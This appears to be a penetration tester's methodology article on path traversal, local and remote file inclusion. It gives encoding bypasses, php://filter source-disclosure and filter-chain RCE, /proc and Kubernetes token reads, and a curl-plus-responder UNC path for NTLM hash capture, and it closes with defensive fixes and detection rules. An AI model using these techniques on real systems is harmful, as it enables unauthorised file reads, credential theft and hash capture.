# LFI, RFI and path traversal: an unauthenticated seat at the filesystem, and the read that ends the engagement

Path traversal is the oldest web vulnerability class on my list and it still pays, because file-handling code sits below the framework's defense layer and keeps being written by hand: download endpoints, invoice and report generators, importers, template loaders, log viewers, export features. The craft has never been the payload -- `../` has not changed in twenty-five years -- it is recognizing the sink through its disguise, confirming the read cleanly with one variant per request, and then choosing the escalation path that matches the estate. My operating thesis after a decade of this: a traversal that "only reads" is never only a read, because the filesystem is where every secret the application holds eventually rests, and the attacker gets to choose the order of their enumeration while the defender gets no signal that enumeration is happening at all.

## Recognizing the sink through its disguise

Traversable parameters rarely announce themselves. The tells: values shaped like filenames or fragments (`?file=invoice_2024.pdf`, `?lang=en`, `?tpl=header`, `?page=contact`), download endpoints that answer with `Content-Disposition: attachment`, error strings that echo a path back, parameters whose value changes the format of the response but not its structure. Confirm with a read that is harmless and unambiguous -- `../../../../etc/passwd` on Linux, `..\..\windows\win.ini` on Windows -- and vary traversal depth because you rarely know how deep the web root sits. When normalization appears to eat your dots, try an absolute path with no traversal at all (`/etc/passwd`), because some implementations strip leading `../` but pass absolute paths straight through. The encoding ladder is stack-specific: double URL-encoding (`%252e%252e%252f`) where the application decodes twice, `%c0%ae` overlong UTF-8 on legacy Java, `....//` against naive replace-once filters, and a trailing null byte only on genuinely old PHP (pre-5.3.4), where I still test once per legacy estate because I have been surprised twice. The discipline that keeps this defensible is one variant per request with notes, so when one lands you know exactly which mechanism won and can reproduce it.

## PHP wrappers: the escalation nobody budgets for

On PHP the read primitive converts to a source-disclosure primitive through the filter wrapper: `php://filter/convert.base64-encode/resource=index.php` returns the application source base64-encoded, sidestepping servers that would execute an included PHP file. Source disclosure is where the real findings live -- database credentials, third-party API keys, hardcoded secrets, and the logic flaws invisible from the outside. The filter-chain technique goes further: stacking conversion filters (`convert.iconv.utf-8.utf-16|convert.iconv.utf-16.utf-8|...` repeated until the byte stream produces the desired prefix) makes `php://filter` RCE reachable from a plain read on modern PHP, with no `allow_url_include` required. The full wrapper inventory is a capability inventory: `data://` text/plain payloads where `allow_url_include=On`, `phar://` archive metadata deserialization on PHP before 8.0 for any code path that touches an attacker-supplied phar with filesystem functions, and `zip://` for the archives the application already accepts. Wrapper support is configuration- and version-dependent, so test the matrix against the target's actual PHP version instead of assuming from the cheat sheet.

```
# source disclosure in one request
curl -s "https://target/download.php?file=php://filter/convert.base64-encode/resource=index.php" | base64 -d
```

## Log poisoning and the /proc shortcut

The classic walk from read to execution writes attacker-controlled content into a file the server later includes or executes: access logs with a poisoned `User-Agent`, PHP session files under `/var/lib/php/sessions/sess_<PHPSESSID>`, mail spools, application temp files, uploaded files whose extension was validated but whose storage path the traversal reaches. Each has prerequisites -- the log must be readable, the session handler must be files, the include must be dynamic -- and each is verified with a read before any write. The modern variant needs no write at all: on containerized estates `/proc/self/environ`, `/proc/self/cmdline`, and `/proc/self/mounts` deliver environment variables, full command lines, and secrets volume locations through a pure read, and `/proc/<pid>/environ` lets you walk every process on the host. In Kubernetes, `/proc/self/cgroup` names the pod and `/var/run/secrets/kubernetes.io/serviceaccount/token` sits on a known path for every container that mounts it. I have converted more plain-read traversals into Critical findings through `/proc` than through any write primitive, and it leaves no trace in application logs -- the reads look like normal requests to the same endpoint that served the victim's last download.

## RFI died; the discovery skill transferred

Remote file inclusion is nearly extinct in the wild because `allow_url_include` has been Off by default in PHP for over fifteen years, but it survives in legacy internal tooling, in appliance firmware, and in Java paths that load classes or resources from URLs. Where it exists it is trivially Critical; where it does not, the exposed include points almost always still accept local paths, so the enumeration work transfers intact. The transferable skill is inclusion-point discovery -- finding the parameter that decides which file the server loads -- and the inclusion source is a configuration detail you test after, not before. This is also why traversal methodology belongs in every internal-network engagement: inclusion points on internal Java services and management interfaces are found the same way as on the web tier, and the internal ones rarely have even the minimal filtering the internet-facing tier accumulated.

## Windows estates and second-order reads

```
# non-destructive NTLM-capture canary via a UNC traversal value
curl -s "https://target/download.php?file=\\\\10.10.10.9\\share\\x" --max-time 5
# responder side (your own infra, in-scope hosts only)
sudo responder -I eth0 -v
```

On Windows the grammar changes: backslashes, drive letters (`C:\`), and UNC paths (`\\attacker\share\x`) that fire NTLM authentication at a host you control -- which turns the traversal into a hash-capture primitive via SMB, testable non-destructively with `responder -I eth0` and a canary UNC path. The second-order reads matter more than the first: readable `web.config` means connection strings and machineKey values; readable `C:\Windows\System32\inetsrv\config\applicationHost.config` means every IIS binding and credential; readable `C:\inetpub\logs\LogFiles\` means a record of every request anyone made, including other attackers'; readable `GroupPolicy` script paths means deployment passwords. A traversal is an enumeration primitive, and treating it as one -- building a filesystem map, reading configs, extracting credentials, pivoting off them -- is what separates the finding that gets a Low from the chain that gets a Critical.

## What defenders get wrong, and what remains observable

Defense fails in consistent patterns: blocklists on literal `../` that miss encoding layers, chroot assumptions that never held (the application user can still read the application's own secrets), and the belief that a download endpoint is low risk because it "only serves files". The durable fix is architecture, not filtering: resolve the resource server-side against an allowlist of identifiers -- `?doc=142` never `?doc=invoice.pdf` -- reject any client-supplied path component, canonicalize before checking, and run the file-serving tier with minimum readable surface. What remains observable when the attack succeeds is the request itself, because traversal enumeration is not stealthy at the HTTP layer even when it is at the host layer:

| Signal | Telemetry | Meaning | Noise |
|---|---|---|---|
| Encoded traversal in URI | IIS `cs-uri-query`, Apache `%{REQUEST_URI}` | automated or manual traversal | medium (scanners) |
| php://filter in parameter | WAF rule (OWASP CRS 930120/930100) | source-disclosure attempt | low |
| UNC path in any parameter | Sysmon Event ID 3, 445 outbound | NTLM capture via traversal | very low |
| Long uniform responses from one endpoint | IIS sc-status 200 + anomalous sc-bytes | successful file reads, no errors | low |
| /proc reads from a web process | auditd openat on procfs, path contains environ | container credential theft | very low |
| Traversal followed by auth from new IP | 4624 after 400/500 burst | read-to-credential pivot | low |

The durable server-side telemetry for the read itself is syscall-level: an `auditd` rule such as `-a always,exit -F arch=b64 -S openat -F path=/etc/shadow -F success=1` catches the read no matter how the web layer encoded it. Every traversal I have found in the last five years was in hand-written file handling; the frameworks solved this class, and the custom code never got the memo.

A field note that shapes how I scope: on a two-week engagement I found the sink on day one in a branded PDF-export feature the client called "harmless internal tooling", and the read chain (`web.config` -> internal API credentials -> domain foothold) consumed more billable hours than the entire external perimeter combined. The client's own threat model had ranked the endpoint as Informational because no security scanner ever flagged it -- the disguise is the point.

**A traversal is not a file-read bug -- it is an unauthenticated seat at the server's filesystem, and the file you read first should always be the one that ends the engagement.**

---

**Hasan Adibara** -- Pentest Team Lead (MTN Irancell), Red Team Operations, Web & Network Penetration Testing. PTES / OWASP / MITRE ATT&CK.
